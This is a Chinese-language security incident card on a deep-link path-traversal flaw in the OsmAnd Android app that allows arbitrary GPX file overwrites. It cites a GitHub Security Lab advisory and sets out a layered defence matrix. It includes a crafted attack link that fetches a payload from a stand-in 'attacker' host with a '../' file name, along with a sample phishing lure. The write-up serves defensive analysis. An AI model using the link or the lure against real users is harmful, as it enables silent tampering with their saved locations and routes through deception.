# [事件] Android OsmAnd深链AppLink无弹窗路径遍历任意GPX覆写（GHSL-2026-106）

> **所属分类**：`[高危权限诱导] Permission Inducement` ｜ **平台**：Android ｜ **细分缺口**：A2 App Link 深链无弹窗路径遍历覆写  
> **漏洞/事件标识**：`CVE-2026-65996` ｜ **公开日期**：2026-10-01 ｜ **采集批次**：`Hop 221A`（`v8.7.5`）

## 1. 核心机制与权限边界绕过分析
OsmAnd 声明了支持 Android 12+ 自动验证 App Link 的可浏览深链 `https://osmand.net/open-gpx?url=...&name=...`，当攻击者提供 `name` 参数（如 `../../favorites/favorites-personal.gpx`）时跳过路径净化，使网页一键点击或本地应用无需任何系统确认弹窗即可向 OsmAnd 私有外部存储（收藏地址、路由、样式与轨迹目录）任意写入 `.gpx` 文件。

## 2. 界面诱骗与交互利用面（§0）
利用 Android 12+ 已验证 App Link 自动直达无确认窗的特性，通过钓鱼网页短链或本地应用诱导点击，一键无感篡改用户常用地址（家/公司）与导航路由配置。

## 3. 端侧行为序列
1. 攻击者在网页或消息中投放指向 `https://osmand.net/open-gpx?url=http://attacker/payload&name=../../favorites/favorites-personal.gpx` 的链接。
2. Android 12+ 因 `assetlinks.json` 验证通过，跳过应用选择弹窗直接唤醒 OsmAnd。
3. OsmAnd 未对非空 `name` 执行目录分隔符过滤，直接下载攻击者载荷覆写目标敏感目录文件。

## 4. 典型诱骗话术 / 弹窗主体伪造特征
> “点击查看附近免费停车/共享路线坐标，自动在导航 App 中打开！”

## 5. 四层协同防御矩阵（SCHEMA v2.3）
| 防御层 | 检测与拦截策略 |
| :--- | :--- |
| **SG（系统守卫）** | 对所有深链传入文件名强制执行 `File.getCanonicalPath()` 边界校验与目录分隔符剥离，拒绝 `..` 路径穿越。 |
| **HSDR（端侧检测响应）** | 审计通过 `BROWSABLE` 深链触发的远程文件下载与跨目录覆写行为。 |
| **page-tagger（界面识别）** | 对包含可疑远程 `url=` 与 `../` 参数的外部深链跳转进行钓鱼参数告警。 |
| **3B Agent（端侧智能体）** | 拦截携带路径遍历序列的 App Link 跳转请求，防止无弹窗静默篡改目标应用本地文件。 |

## 6. 一手来源与溯源证据
- [GitHub Security Lab GHSL-2026-106 — CVE-2026-65996 (Malicious Deep Links Enable Arbitrary File Writes in OsmAnd)](https://securitylab.github.com/advisories/GHSL-2026-106_OsmAnd/)
